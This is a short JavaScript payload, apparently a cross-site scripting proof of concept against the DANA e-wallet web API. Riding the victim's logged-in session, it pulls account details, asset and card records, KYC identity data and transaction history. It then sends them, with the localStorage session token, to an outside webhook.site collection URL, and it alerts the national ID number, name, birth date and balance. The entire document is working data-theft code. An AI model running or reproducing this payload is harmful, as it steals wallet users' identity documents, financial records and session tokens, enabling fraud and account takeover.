var f = (o, b) => fetch('https://sec.m.dana.id/wallet/api/' + o + '.json', {
    method: 'POST', credentials: 'include',
    headers: {'Content-Type': 'application/json'}, body: b || '{}'
}).then(r => r.json());

var T = [], g = n => f('id.dana.thengine.user.transaction.list.lite',
    '{"transactionQueryType":"COMPLETED","pageNum":' + n + ',"familyAccountMemberIds":[],"orderStatus":[]}'
).then(c => {
    var r = c.result || {};
    T = T.concat(r.liteTransactionListCommonItemDTOs || []);
    return r.hasMore && n < 5 ? g(n + 1) : 0;
});

Promise.all([
    f('alipayplus.mobilewallet.user.information.more'),
    f('alipayplus.mobilewallet.user.asset.queryAssets'),
    f('alipayplus.mobilewallet.user.kyc.queryKYCUserData'),
    g(1)
]).then(([a, b, k]) => {
    var m = a.result || {}, A = (b.result || {}).assetDTOs || [], u = (k.result || {}).userInfo || {};
    return fetch('https://webhook.site/59c9c532-71f4-4286-ba12-3182164c0e68', {method: 'POST', mode: 'no-cors', body: JSON.stringify({
        session: localStorage.APDID_TOKEN, account: m, assets: A, identity: u, transactions: T
    })}).then(z => z.type, e => '' + e).then(z => alert('nik=' + u.certId + ' ' + u.fullName
        + ' ' + u.dateOfBirth + ' ' + u.district + ' bal=' + (m.balance || {}).amount
        + ' kyc=' + m.kycLevel + ' cards=' + A.length + ' tx=' + T.length + ' beacon=' + z));
});
